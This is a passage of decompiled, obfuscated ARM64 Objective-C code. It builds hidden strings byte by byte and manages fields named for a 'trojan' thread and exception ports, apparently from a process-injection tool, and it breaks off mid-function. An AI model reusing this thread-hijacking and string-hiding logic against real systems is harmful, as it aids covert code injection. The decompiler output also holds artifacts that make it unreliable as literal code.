    *(uint64_t *)(frame + 0x18c) = 0xb0;  /* 0x1013c18f8 */
    *(uint64_t *)(frame + 0x180) = 0x101fa2ae0;  /* 0x1013c18fc */
    *(uint64_t *)(frame + 0x17c) = 0xb0;  /* 0x1013c1900 */
    *(uint64_t *)(frame + 0x170) = 0x101fa2ae0;  /* 0x1013c1904 */
    *(uint64_t *)(frame + 0x16c) = 0xb1;  /* 0x1013c1908 */
    if (((*(uint32_t *)(0x102083f10)) == 0x0 ) goto L_1013c193c;  /* 0x1013c1910 */
    goto L_1013c1914;  /* 0x1013c1910 */
    *(uint64_t *)(0x102083f10) = 0x1;  /* 0x1013c1918 */
    *(uint64_t *)(frame + 0x24c) = self->_safeIdleParked;  /* 0x1013c1928 */
    goto *(dispatch_101fa4cc0[self->_safeIdleParked]);  /* table 101fa4cc0, 64 entries; first: 0x1013c2924, 0x1013c2b50, 0x1013c2b50, 0x1013c2940, 0x1013c2964, 0x1013c2b50 ... */  /* 0x1013c1938 */
    *(uint8_t *)(0x101fa0310) = 0xcb;  /* 0x1013c1960 */
    *(uint8_t *)(0x101fa0310 + 0x1) = 0x65;  /* 0x1013c1974 */
    *(uint8_t *)(0x101fa0310 + 0x2) = 0x6d;  /* 0x1013c1980 */
    *(uint8_t *)(0x101fa0310 + 0x3) = (0xa0 & ~ 0x23) | 0x3 ^ 0xec;  /* 0x1013c19a4 */
    *(uint8_t *)(0x101fa0310 + 0x4) = 0x74;  /* 0x1013c19b0 */
    *(uint8_t *)(0x101fa0310 + 0x5) = 0xa4;  /* 0x1013c19cc */
    *(uint8_t *)(0x101fa0310 + 0x6) = 0x43;  /* 0x1013c19d8 */
    *(uint8_t *)(0x101fa0310 + 0x7) = (0xa & ~ 0x6b) | 0x61;  /* 0x1013c19f8 */
    *(uint8_t *)(0x101fa0310 + 0x8) = (0x3c & ~ 0xaa) | 0x82 ^ 0xfa;  /* 0x1013c1a1c */
    *(uint8_t *)(0x101fa0310 + 0x9) = 0x6c;  /* 0x1013c1a2c */
    *(uint8_t *)(0x101fa0310 + 0xa) = 0x20;  /* 0x1013c1a40 */
    *(uint8_t *)(0x101fa0310 + 0xb) = 0x7f;  /* 0x1013c1a54 */
    *(uint8_t *)(0x101fa0310 + 0xc) = 0x71;  /* 0x1013c1a68 */
    *(uint8_t *)(0x101fa0310 + 0xd) = 0x66;  /* 0x1013c1a74 */
    *(uint8_t *)(0x101fa0310 + 0xe) = 0x65;  /* 0x1013c1a84 */
    *(uint8_t *)(0x101fa0310 + 0xf) = (0xaf & ~ 0x8f) | 0x0;  /* 0x1013c1aa0 */
    *(uint8_t *)(0x101fa0310 + 0x10) = (0xa7 & ~ 0xce) | 0x48;  /* 0x1013c1abc */
    *(uint8_t *)(0x101fa0310 + 0x11) = 0x64;  /* 0x1013c1acc */
    *(uint8_t *)(0x101fa0310 + 0x12) = 0xffffff6c;  /* 0x1013c1ad8 */
    *(uint8_t *)(0x101fa0310 + 0x13) = 0x67;  /* 0x1013c1aec */
    *(uint8_t *)(0x101fa0310 + 0x14) = (0x8b | ~ 0x54) & 0x74;  /* 0x1013c1b08 */
    *(uint8_t *)(0x101fa0310 + 0x15) = 0x55555575;  /* 0x1013c1b14 */
    *(uint8_t *)(0x101fa0310 + 0x16) = 0x6e;  /* 0x1013c1b20 */
    *(uint8_t *)(0x101fa0310 + 0x17) = 0x67;  /* 0x1013c1b38 */
    *(uint8_t *)(0x101fa0310 + 0x18) = 0x9b;  /* 0x1013c1b58 */
    *(uint8_t *)(0x101fa0310 + 0x19) = 0xffffff70;  /* 0x1013c1b64 */
    *(uint8_t *)(0x101fa0310 + 0x1a) = (0x2b & ~ 0x88) | 0x80 ^ 0xc6;  /* 0x1013c1b84 */
    *(uint8_t *)(0x101fa0310 + 0x1b) = 0xffffff92;  /* 0x1013c1ba0 */
    *(uint8_t *)(0x101fa0310 + 0x1c) = 0x74;  /* 0x1013c1bb4 */
    *(uint8_t *)(0x101fa0310 + 0x1d) = 0x65;  /* 0x1013c1bc4 */
    *(uint8_t *)(0x101fa0310 + 0x1e) = 0x64;  /* 0x1013c1bd4 */
    *(uint8_t *)(0x101fa0310 + 0x1f) = 0x74;  /* 0x1013c1be8 */
    *(uint8_t *)(0x101fa0310 + 0x20) = (0x38 & ~ 0x16) | 0x6 ^ 0x4b;  /* 0x1013c1c08 */
    *(uint8_t *)(0x101fa0310 + 0x21) = (0x8c & ~ 0xf4) | 0x70;  /* 0x1013c1c20 */
    *(uint8_t *)(0x101fa0310 + 0x22) = 0x63;  /* 0x1013c1c30 */
    *(uint8_t *)(0x101fa0310 + 0x23) = 0x7f;  /* 0x1013c1c48 */
    *(uint8_t *)(0x101fa0310 + 0x24) = 0x70;  /* 0x1013c1c54 */
    *(uint8_t *)(0x101fa0310 + 0x25) = 0x74;  /* 0x1013c1c64 */
    *(uint8_t *)(0x101fa0310 + 0x26) = 0x6d;  /* 0x1013c1c7c */
    *(uint8_t *)(0x101fa0310 + 0x27) = 0xffffffffffffffff;  /* 0x1013c1c90 */
    *(uint8_t *)(0x101fa0310 + 0x28) = 0x6e;  /* 0x1013c1ca0 */
    *(uint8_t *)(0x101fa0310 + 0x29) = 0x20;  /* 0x1013c1cb0 */
    *(uint8_t *)(0x101fa0310 + 0x2a) = 0x71;  /* 0x1013c1cc8 */
    *(uint8_t *)(0x101fa0310 + 0x2b) = (0x3e & ~ 0x7a) | 0x40 ^ 0x27;  /* 0x1013c1ce8 */
    *(uint8_t *)(0x101fa0310 + 0x2c) = 0x3d;  /* 0x1013c1cf4 */
    *(uint8_t *)(0x101fa0310 + 0x2d) = 0x30;  /* 0x1013c1d04 */
    *(uint8_t *)(0x101fa0310 + 0x2e) = 0x78;  /* 0x1013c1d14 */
    *(uint8_t *)(0x101fa0310 + 0x2f) = (0x97 & ~ 0xbe) | 0x28 ^ 0xc;  /* 0x1013c1d38 */
    *(uint8_t *)(0x101fa0310 + 0x30) = 0x6f;  /* 0x1013c1d4c */
    *(uint8_t *)(0x101fa0310 + 0x31) = 0x6c;  /* 0x1013c1d5c */
    *(uint8_t *)(0x101fa0310 + 0x32) = (0x36 & ~ 0x4e) | 0x48;  /* 0x1013c1d74 */
    *(uint8_t *)(0x101fa0310 + 0x33) = (0x74 & ~ 0x2) | 0x2 ^ 0x56;  /* 0x1013c1d90 */
    *(uint8_t *)(0x101fa0310 + 0x34) = 0x6c;  /* 0x1013c1da0 */
    *(uint8_t *)(0x101fa0310 + 0x35) = 0x72;  /* 0x1013c1dac */
    *(uint8_t *)(0x101fa0310 + 0x36) = 0x1111113d;  /* 0x1013c1db8 */
    *(uint8_t *)(0x101fa0310 + 0x37) = (0xb2 & ~ 0xf8) | 0x48 ^ 0x7a;  /* 0x1013c1dd8 */
    *(uint8_t *)(0x101fa0310 + 0x38) = 0x78;  /* 0x1013c1dec */
    *(uint8_t *)(0x101fa0310 + 0x39) = 0x2d;  /* 0x1013c1e04 */
    *(uint8_t *)(0x101fa0310 + 0x3a) = (0x36 & ~ 0x5a) | 0x48;  /* 0x1013c1e18 */
    *(uint8_t *)(0x101fa0310 + 0x3b) = (0xa1 & ~ 0xcd) | 0x4c;  /* 0x1013c1e34 */
    *(uint8_t *)(0x101fa0310 + 0x3c) = 0x78;  /* 0x1013c1e40 */
    *(uint8_t *)(0x101fa0310 + 0x3d) = 0x20;  /* 0x1013c1e50 */
    *(uint8_t *)(0x101fa0310 + 0x3e) = 0x65;  /* 0x1013c1e60 */
    *(uint8_t *)(0x101fa0310 + 0x3f) = 0x78;  /* 0x1013c1e6c */
    *(uint8_t *)(0x101fa0310 + 0x40) = (0x97 & ~ 0xe7) | 0x60;  /* 0x1013c1e80 */
    *(uint8_t *)(0x101fa0310 + 0x41) = (0xb9 & ~ 0xc8) | 0x40 ^ 0x14;  /* 0x1013c1ea4 */
    *(uint8_t *)(0x101fa0310 + 0x42) = (0x3b & ~ 0x58) | 0x40;  /* 0x1013c1ec0 */
    *(uint8_t *)(0x101fa0310 + 0x43) = 0x74;  /* 0x1013c1ecc */
    *(uint8_t *)(0x101fa0310 + 0x44) = 0x7d;  /* 0x1013c1ee0 */
    *(uint8_t *)(0x101fa0310 + 0x45) = (0xf2 & ~ 0x96) | 0x4;  /* 0x1013c1efc */
    *(uint8_t *)(0x101fa0310 + 0x46) = 0x3d;  /* 0x1013c1f0c */
    *(uint8_t *)(0x101fa0310 + 0x47) = 0x7e;  /* 0x1013c1f20 */
    *(uint8_t *)(0x101fa0310 + 0x48) = 0x78;  /* 0x1013c1f2c */
    *(uint8_t *)(0x101fa0310 + 0x49) = 0x25;  /* 0x1013c1f38 */
    *(uint8_t *)(0x101fa0310 + 0x4a) = 0x6c;  /* 0x1013c1f48 */
    *(uint8_t *)(0x101fa0310 + 0x4b) = 0x6c;  /* 0x1013c1f5c */
    *(uint8_t *)(0x101fa0310 + 0x4c) = 0x78;  /* 0x1013c1f68 */
    *(uint8_t *)(0x101fa0310 + 0x4d) = 0x2e;  /* 0x1013c1f78 */
    *(uint8_t *)(0x101fa0310 + 0x4e) = 0xffffff00;  /* 0x1013c1f84 */
    *(uint8_t *)(0x101fa0280) = 0x52;  /* 0x1013c1fa0 */
    *(uint8_t *)(0x101fa0280 + 0x1) = 0x65;  /* 0x1013c1fb0 */
    *(uint8_t *)(0x101fa0280 + 0x2) = (0x74 & ~ 0xbc) | 0x88 ^ 0xa5;  /* 0x1013c1fcc */
    *(uint8_t *)(0x101fa0280 + 0x3) = 0x6f;  /* 0x1013c1fdc */
    *(uint8_t *)(0x101fa0280 + 0x4) = 0x74;  /* 0x1013c1fe8 */
    *(uint8_t *)(0x101fa0280 + 0x5) = 0x1a | (0xc5 & ~ 0x5f);  /* 0x1013c2004 */
    /* 0x1013c2010: bfxil w10, w9, #0, #1 */
    *(uint8_t *)(0x101fa0280 + 0x6) = 0xbd;  /* 0x1013c2014 */
    *(uint8_t *)(0x101fa0280 + 0x7) = 0x61;  /* 0x1013c2024 */
    *(uint8_t *)(0x101fa0280 + 0x8) = 0x6c;  /* 0x1013c2034 */
    *(uint8_t *)(0x101fa0280 + 0x9) = 0xdb & (0xa5 | ~ 0xc9);  /* 0x1013c2050 */
    *(uint8_t *)(0x101fa0280 + 0xa) = 0xffffffffffffffe7;  /* 0x1013c2064 */
    *(uint8_t *)(0x101fa0280 + 0xb) = (0x86 & ~ 0xb2) | 0x30 ^ 0x47;  /* 0x1013c2088 */
    *(uint8_t *)(0x101fa0280 + 0xc) = 0x71;  /* 0x1013c209c */
    *(uint8_t *)(0x101fa0280 + 0xd) = 0x66;  /* 0x1013c20ac */
    *(uint8_t *)(0x101fa0280 + 0xe) = 0xde;  /* 0x1013c20c8 */
    *(uint8_t *)(0x101fa0280 + 0xf) = (0x19 & ~ 0x29) | 0x20 ^ 0x10;  /* 0x1013c20e8 */
    *(uint8_t *)(0x101fa0280 + 0x10) = (0xd0 & ~ 0xb9) | 0x29;  /* 0x1013c20fc */
    *(uint8_t *)(0x101fa0280 + 0x11) = 0x64;  /* 0x1013c2108 */
    *(uint8_t *)(0x101fa0280 + 0x12) = (0x9b & ~ 0xf7) | 0x64;  /* 0x1013c2124 */
    *(uint8_t *)(0x101fa0280 + 0x13) = 0x65;  /* 0x1013c2130 */
    *(uint8_t *)(0x101fa0280 + 0x14) = 0x20;  /* 0x1013c2140 */
    *(uint8_t *)(0x101fa0280 + 0x15) = 0xef & (0x91 | ~ 0xe5);  /* 0x1013c215c */
    *(uint8_t *)(0x101fa0280 + 0x16) = (0xd7 | ~ 0x41) & 0x69;  /* 0x1013c2174 */
    *(uint8_t *)(0x101fa0280 + 0x17) = 0x6d;  /* 0x1013c2180 */
    *(uint8_t *)(0x101fa0280 + 0x18) = 0x65;  /* 0x1013c2194 */
    *(uint8_t *)(0x101fa0280 + 0x19) = 0x64;  /* 0x1013c21a4 */
    *(uint8_t *)(0x101fa0280 + 0x1a) = 0x20;  /* 0x1013c21b4 */
    *(uint8_t *)(0x101fa0280 + 0x1b) = 0x6f;  /* 0x1013c21c4 */
    *(uint8_t *)(0x101fa0280 + 0x1c) = 0x75;  /* 0x1013c21d0 */
    *(uint8_t *)(0x101fa0280 + 0x1d) = 0x74;  /* 0x1013c21dc */
    *(uint8_t *)(0x101fa0280 + 0x1e) = 0x20;  /* 0x1013c21ec */
    *(uint8_t *)(0x101fa0280 + 0x1f) = 0x77;  /* 0x1013c21f8 */
    *(uint8_t *)(0x101fa0280 + 0x20) = 0x61;  /* 0x1013c2208 */
    *(uint8_t *)(0x101fa0280 + 0x21) = 0x6b;  /* 0x1013c2220 */
    *(uint8_t *)(0x101fa0280 + 0x22) = 0x85;  /* 0x1013c2238 */
    *(uint8_t *)(0x101fa0280 + 0x23) = 0x69;  /* 0x1013c2244 */
    *(uint8_t *)(0x101fa0280 + 0x24) = 0x6e;  /* 0x1013c2250 */
    *(uint8_t *)(0x101fa0280 + 0x25) = 0x9a;  /* 0x1013c2268 */
    *(uint8_t *)(0x101fa0280 + 0x26) = 0xb9;  /* 0x1013c2284 */
    *(uint8_t *)(0x101fa0280 + 0x27) = 0x10 | (0x8d & ~ 0x14);  /* 0x1013c229c */
    *(uint8_t *)(0x101fa0280 + 0x28) = 0x8e;  /* 0x1013c22b8 */
    *(uint8_t *)(0x101fa0280 + 0x29) = 0x72;  /* 0x1013c22c8 */
    *(uint8_t *)(0x101fa0280 + 0x2a) = 0xff & (0x42 | ~ 0x62);  /* 0x1013c22e8 */
    *(uint8_t *)(0x101fa0280 + 0x2b) = 0x70;  /* 0x1013c22f8 */
    *(uint8_t *)(0x101fa0280 + 0x2c) = 0x61;  /* 0x1013c2304 */
    *(uint8_t *)(0x101fa0280 + 0x2d) = 0x72;  /* 0x1013c2314 */
    *(uint8_t *)(0x101fa0280 + 0x2e) = 0x6b;  /* 0x1013c2324 */
    *(uint8_t *)(0x101fa0280 + 0x2f) = 0x65;  /* 0x1013c2330 */
    *(uint8_t *)(0x101fa0280 + 0x30) = 0x64;  /* 0x1013c233c */
    *(uint8_t *)(0x101fa0280 + 0x31) = (0x74 & ~ 0x54) | 0x0;  /* 0x1013c2350 */
    *(uint8_t *)(0x101fa0280 + 0x32) = 0xa9;  /* 0x1013c236c */
    *(uint8_t *)(0x101fa0280 + 0x33) = 0x78;  /* 0x1013c2378 */
    *(uint8_t *)(0x101fa0280 + 0x34) = (0x43 & ~ 0x20) | 0x20;  /* 0x1013c2394 */
    *(uint8_t *)(0x101fa0280 + 0x35) = 0x12 | (0xc8 & ~ 0x52);  /* 0x1013c23b0 */
    *(uint8_t *)(0x101fa0280 + 0x36) = 0x74;  /* 0x1013c23c4 */
    *(uint8_t *)(0x101fa0280 + 0x37) = 0x74;  /* 0x1013c23d4 */
    *(uint8_t *)(0x101fa0280 + 0x38) = 0x77777769;  /* 0x1013c23e0 */
    *(uint8_t *)(0x101fa0280 + 0x39) = 0x7f;  /* 0x1013c23f4 */
    *(uint8_t *)(0x101fa0280 + 0x3a) = 0x93;  /* 0x1013c240c */
    *(uint8_t *)(0x101fa0280 + 0x3b) = (0xcd & ~ 0xe3) | 0x22;  /* 0x1013c2428 */
    *(uint8_t *)(0x101fa0280 + 0x3c) = 0x3e;  /* 0x1013c244c */
    *(uint8_t *)(0x101fa0200) = 0x34;  /* 0x1013c2474 */
    *(uint8_t *)(0x101fa0200 + 0x1) = 0x7d;  /* 0x1013c2488 */
    *(uint8_t *)(0x101fa0200 + 0x2) = 0x6d;  /* 0x1013c2498 */
    *(uint8_t *)(0x101fa0200 + 0x3) = (0xa & ~ 0x65) | 0x65;  /* 0x1013c24b4 */
    *(uint8_t *)(0x101fa0200 + 0x4) = 0xffffff74;  /* 0x1013c24c0 */
    *(uint8_t *)(0x101fa0200 + 0x5) = 0x21;  /* 0x1013c24d8 */
    *(uint8_t *)(0x101fa0200 + 0x6) = 0x14 | (0xa8 & ~ 0x14);  /* 0x1013c24f8 */
    *(uint8_t *)(0x101fa0200 + 0x7) = 0x7f;  /* 0x1013c2510 */
    *(uint8_t *)(0x101fa0200 + 0x8) = 0x6c;  /* 0x1013c251c */
    *(uint8_t *)(0x101fa0200 + 0x9) = (0x25 & ~ 0x1c) | 0x18 ^ 0x55555555;  /* 0x1013c253c */
    *(uint8_t *)(0x101fa0200 + 0xa) = (0x68 & ~ 0x48) | 0x0;  /* 0x1013c2554 */
    *(uint8_t *)(0x101fa0200 + 0xb) = (0xe6 | ~ 0x6a) & 0x7b;  /* 0x1013c2568 */
    *(uint8_t *)(0x101fa0200 + 0xc) = (0x9 | ~ 0x97) & 0xf7;  /* 0x1013c2580 */
    *(uint8_t *)(0x101fa0200 + 0xd) = 0x66;  /* 0x1013c2590 */
    *(uint8_t *)(0x101fa0200 + 0xe) = 0x65;  /* 0x1013c259c */
    *(uint8_t *)(0x101fa0200 + 0xf) = 0x20;  /* 0x1013c25ac */
    *(uint8_t *)(0x101fa0200 + 0x10) = 0x86 | (0x79 & ~ 0xef);  /* 0x1013c25c4 */
    *(uint8_t *)(0x101fa0200 + 0x11) = (0x7d & ~ 0x19) | 0x0;  /* 0x1013c25e0 */
    *(uint8_t *)(0x101fa0200 + 0x12) = 0x6c;  /* 0x1013c25ec */
    /* 0x1013c25f8: bfxil w10, w9, #0, #5 */
    *(uint8_t *)(0x101fa0200 + 0x13) = 0x85;  /* 0x1013c25fc */
    *(uint8_t *)(0x101fa0200 + 0x14) = 0x20;  /* 0x1013c2608 */
    *(uint8_t *)(0x101fa0200 + 0x15) = 0xeeeeee65;  /* 0x1013c2614 */
    *(uint8_t *)(0x101fa0200 + 0x16) = 0x80 | (0x4f & ~ 0xc8);  /* 0x1013c2630 */
    *(uint8_t *)(0x101fa0200 + 0x17) = 0x7b;  /* 0x1013c2648 */
    *(uint8_t *)(0x101fa0200 + 0x18) = 0x65;  /* 0x1013c2654 */
    *(uint8_t *)(0x101fa0200 + 0x19) = 0xffffffffffffffff;  /* 0x1013c2668 */
    *(uint8_t *)(0x101fa0200 + 0x1a) = (0xb1 & ~ 0xd3) | 0x42 ^ 0x16;  /* 0x1013c2688 */
    *(uint8_t *)(0x101fa0200 + 0x1b) = 0x69;  /* 0x1013c2698 */
    *(uint8_t *)(0x101fa0200 + 0x1c) = 0x6f;  /* 0x1013c26b0 */
    *(uint8_t *)(0x101fa0200 + 0x1d) = 0x6e;  /* 0x1013c26c8 */
    *(uint8_t *)(0x101fa0200 + 0x1e) = 0xfffffffffffffffb;  /* 0x1013c26dc */
    *(uint8_t *)(0x101fa0200 + 0x1f) = 0x11111173;  /* 0x1013c26e8 */
    *(uint8_t *)(0x101fa0200 + 0x20) = 0x74;  /* 0x1013c26f4 */
    *(uint8_t *)(0x101fa0200 + 0x21) = 0x6f;  /* 0x1013c2708 */
    *(uint8_t *)(0x101fa0200 + 0x22) = 0x7b;  /* 0x1013c2720 */
    *(uint8_t *)(0x101fa0200 + 0x23) = (0x62 & ~ 0x3) | 0x1;  /* 0x1013c2738 */
    *(uint8_t *)(0x101fa0200 + 0x24) = 0x67;  /* 0x1013c2748 */
    *(uint8_t *)(0x101fa0200 + 0x25) = 0x77;  /* 0x1013c2760 */
    *(uint8_t *)(0x101fa0200 + 0x26) = 0x20;  /* 0x1013c2770 */
    *(uint8_t *)(0x101fa0200 + 0x27) = (0xb3 & ~ 0xd2) | 0x40;  /* 0x1013c278c */
    *(uint8_t *)(0x101fa0200 + 0x28) = 0x6c;  /* 0x1013c279c */
    *(uint8_t *)(0x101fa0200 + 0x29) = 0x4e;  /* 0x1013c27b8 */
    *(uint8_t *)(0x101fa0200 + 0x2a) = 0xeeeeee6f;  /* 0x1013c27c4 */
    *(uint8_t *)(0x101fa0200 + 0x2b) = (0x51 & ~ 0x32) | 0x22;  /* 0x1013c27e0 */
    *(uint8_t *)(0x101fa0200 + 0x2c) = 0x6b;  /* 0x1013c27f8 */
    *(uint8_t *)(0x101fa0200 + 0x2d) = 0x7c;  /* 0x1013c280c */
    *(uint8_t *)(0x101fa0200 + 0x2e) = 0x69;  /* 0x1013c2818 */
    *(uint8_t *)(0x101fa0200 + 0x2f) = 0x6f;  /* 0x1013c2824 */
    *(uint8_t *)(0x101fa0200 + 0x30) = 0x6e;  /* 0x1013c2830 */
    *(uint8_t *)(0x101fa0200 + 0x31) = 0x20;  /* 0x1013c283c */
    *(uint8_t *)(0x101fa0200 + 0x32) = 0x66;  /* 0x1013c2850 */
    *(uint8_t *)(0x101fa0200 + 0x33) = 0x65;  /* 0x1013c285c */
    *(uint8_t *)(0x101fa0200 + 0x34) = (0x52 | ~ 0xc4) & 0xed;  /* 0x1013c2878 */
    *(uint8_t *)(0x101fa0200 + 0x35) = (0x67 & ~ 0xb) | 0x8;  /* 0x1013c2894 */
    *(uint8_t *)(0x101fa0200 + 0x36) = 0x65;  /* 0x1013c28ac */
    *(uint8_t *)(0x101fa0200 + 0x37) = 0x7e;  /* 0x1013c28c4 */
    *(uint8_t *)(0x101fa0200 + 0x38) = (0x92 & ~ 0x86) | 0x4 ^ 0x3a;  /* 0x1013c28e0 */
    *(uint8_t *)(0x101fa0200 + 0x39) = 0x0;  /* 0x1013c28f0 */
    *(uint64_t *)(0x102083f10) = 0x1;  /* 0x1013c2900 */
    *(uint64_t *)(frame + 0x24c) = self->_safeIdleParked;  /* 0x1013c2910 */
    goto *(dispatch_101fa4cc0[self->_safeIdleParked]);  /* table 101fa4cc0, 64 entries; first: 0x1013c2924, 0x1013c2b50, 0x1013c2b50, 0x1013c2940, 0x1013c2964, 0x1013c2b50 ... */  /* 0x1013c2920 */
    *(uint64_t *)(frame + 0x23c) = self->_creatingExtraThread;  /* 0x1013c292c */
    goto *(dispatch_101fa4cd0[self->_creatingExtraThread]);  /* table 101fa4cd0, 64 entries; first: 0x1013c2b50, 0x1013c2940, 0x1013c2964, 0x1013c2b50, 0x1013c2988, 0x1013c2b50 ... */  /* 0x1013c293c */
    *(uint64_t *)(frame + 0x22c) = ((self->_trojanThreadAddr) == 0x0 ? 1 : 0);  /* 0x1013c2950 */
    if (((self->_trojanThreadAddr) == 0x0 ) goto L_1013c2b50;  /* 0x1013c2960 */
    goto L_1013c2964;  /* 0x1013c2960 */
    *(uint64_t *)(frame + 0x21c) = ((self->_secondExceptionPort) == 0x0 ? 1 : 0);  /* 0x1013c2974 */
    if (((self->_secondExceptionPort) == 0x0 ) goto L_1013c2b50;  /* 0x1013c2984 */
    goto L_1013c2988;  /* 0x1013c2984 */
    *(uint64_t *)(frame + 0x20c) = self->_cleanupPending;  /* 0x1013c298c */
    goto *(dispatch_101fa4d00[self->_cleanupPending]);  /* table 101fa4d00, 64 entries; first: 0x1013c29bc, 0x1013c29a0, 0x1013c2b50, 0x1013c29bc, 0x1013c2a08, 0x1013c29dc ... */  /* 0x1013c299c */
    *(uint64_t *)(frame + 0x1fc) = self->_destroying;  /* 0x1013c29a8 */
    goto *(dispatch_101fa4d10[self->_destroying]);  /* table 101fa4d10, 64 entries; first: 0x1013c2b50, 0x1013c29bc, 0x1013c2a08, 0x1013c29dc, 0x1013c2a08, 0x1013c2b34 ... */  /* 0x1013c29b8 */
    *(uint64_t *)(frame + 0x1ec) = ((self->_safeIdleException) == 0x0 ? 1 : 0);  /* 0x1013c29c8 */
    if (((self->_safeIdleException) == 0x0 ) goto L_1013c29dc;  /* 0x1013c29d8 */
    goto L_1013c2a08;  /* 0x1013c29d8 */
    uint64_t t_29e4 = (uint64_t)_calloc(0x1, 0x160);  /* 0x1013c29e4 */
    self->_safeIdleException = t_29e4;  /* 0x1013c29e8 */
    *(uint64_t *)(frame + 0x1dc) = (t_29e4 == 0x0 ? 1 : 0);  /* 0x1013c29f4 */
    if ((t_29e4 == 0x0 ) goto L_1013c2b34;  /* 0x1013c2a04 */
    goto L_1013c2a08;  /* 0x1013c2a04 */
    /* 0x1013c2a08: movi v0.2d, #0000000000000000 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x140) = q0;  /* 0x1013c2a0c */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x148) = q0;  /* 0x1013c2a0c */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x120) = q0;  /* 0x1013c2a10 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x128) = q0;  /* 0x1013c2a10 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x100) = q0;  /* 0x1013c2a14 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x108) = q0;  /* 0x1013c2a14 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0xe0) = q0;  /* 0x1013c2a18 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0xe8) = q0;  /* 0x1013c2a18 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0xc0) = q0;  /* 0x1013c2a1c */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0xc8) = q0;  /* 0x1013c2a1c */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0xa0) = q0;  /* 0x1013c2a20 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0xa8) = q0;  /* 0x1013c2a20 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x80) = q0;  /* 0x1013c2a24 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x88) = q0;  /* 0x1013c2a24 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x60) = q0;  /* 0x1013c2a28 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x68) = q0;  /* 0x1013c2a28 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x40) = q0;  /* 0x1013c2a2c */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x48) = q0;  /* 0x1013c2a2c */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x20) = q0;  /* 0x1013c2a30 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x28) = q0;  /* 0x1013c2a30 */
    *(uint64_t *)((frame + 0x0) - 0x160) = q0;  /* 0x1013c2a34 */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x8) = q0;  /* 0x1013c2a34 */
    uint64_t t_2a48 = sub_10100cb50(self->_secondExceptionPort, (frame + 0x0) - 0x160, 0x2710, 0x0, 0x68 & ~ 0x48, 0x97);  /* 0x1013c2a48 */
    *(uint64_t *)(frame + 0x1bc) = t_2a48;  /* 0x1013c2a4c */
    goto *(dispatch_101fa4d40[t_2a48]);  /* table 101fa4d40, 64 entries; first: 0x1013c2a60, 0x1013c2a74, 0x1013c2ac0, 0x1013c2b70, 0x1013c2c6c, 0x1013c2cf0 ... */  /* 0x1013c2a5c */
    goto L_1013c2b44;  /* 0x1013c2a70 */
L_1013c2a74:;
    uint64_t t_2a84 = sub_1013bbf58(((self->_secondThreadReturnTrap) == 0x0 ? 0x401 : self->_secondThreadReturnTrap), @selector(setLastError:), 0x101fa0380, 0x0, 0x68 & ~ 0x48, 0x97);  /* 0x1013c2a84 */
    uint64_t t_2a90 = sub_1013bbf58(*(uint64_t *)((frame + 0x0) - 0x160 + 0x140), @selector(setLastError:), 0x101fa0380, 0x0, 0x68 & ~ 0x48, 0x97);  /* 0x1013c2a90 */
    uint64_t t_2a9c = sub_1013bbf58(*(uint64_t *)((frame + 0x0) - 0x160 + 0x130), @selector(setLastError:), 0x101fa0380, 0x0, 0x68 & ~ 0x48, 0x97);  /* 0x1013c2a9c */
    /* 0x1013c2aa4: ccmp x0, x22, #4, ne */
    *(uint64_t *)(frame + 0x19c) = (t_2a90 == t_2a84 ? 1 : 0);  /* 0x1013c2aac */
    if ((t_2a90 == t_2a84 ) goto L_1013c2b70;  /* 0x1013c2abc */
    goto L_1013c2ac0;  /* 0x1013c2abc */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x8) = *(uint64_t *)((frame + 0x0) - 0x160 + 0x130);  /* 0x1013c2adc */
    *(uint64_t *)((frame + 0x0) - 0x160 + 0x10) = t_2a84;  /* 0x1013c2adc */
    *(uint64_t *)((frame + 0x0) - 0x160) = *(uint64_t *)((frame + 0x0) - 0x160 + 0x140);  /* 0x1013c2ae0 */
    [0x4008000000000214 stringWithFormat:0x101fa03a0];  /* 0x1013c2aec */
    uint64_t t_2af4 = (uint64_t)_objc_retainAutoreleasedReturnValue(0);  /* 0x1013c2af4 */
    id r_2b10 = [self setLastError:t_2af4];  /* 0x1013c2b10 */
    _objc_release(t_2af4);  /* 0x1013c2b18 */
    [self hR9kD3pT6n:(frame + 0x0) - 0x160];  /* 0x1013c2b2c */
    goto L_1013c2b4c;  /* 0x1013c2b30 */
L_1013c2b34:;
L_1013c2b44:;
    [self setLastError:0x101fa0360];  /* 0x1013c2b48 */
L_1013c2b4c:;
L_1013c2b50:;
    return 0x0;  /* 0x1013c2b6c */
    uint64_t t_2b7c = (uint64_t)_memcpy(self->_safeIdleException, (frame + 0x0) - 0x160, 0x160);  /* 0x1013c2b7c */
    self->_safeIdleParked = 0x101;  /* 0x1013c2b84 */
    goto L_1013c2b50;  /* 0x1013c2b8c */
}

- (BOOL)rH5xT9cL3w
{
    uint8_t frame[0xe0];
L_1013c2b90:;
    *(uint64_t *)(frame + 0xc4) = 0x101fa4d60;  /* 0x1013c2bac */
    *(uint64_t *)(frame + 0xc0) = ((*(uint32_t *)(0x102083f14)) == 0x0 ? 1 : 0);  /* 0x1013c2bd4 */
    *(uint64_t *)(frame + 0xb4) = 0x101fa2ae0;  /* 0x1013c2bd8 */
    *(uint64_t *)(frame + 0xb0) = 0xb3;  /* 0x1013c2be0 */
    *(uint64_t *)(frame + 0xa4) = 0x101fa4d70;  /* 0x1013c2bec */
    *(uint64_t *)(frame + 0x94) = 0x101fa4d80;  /* 0x1013c2bf8 */
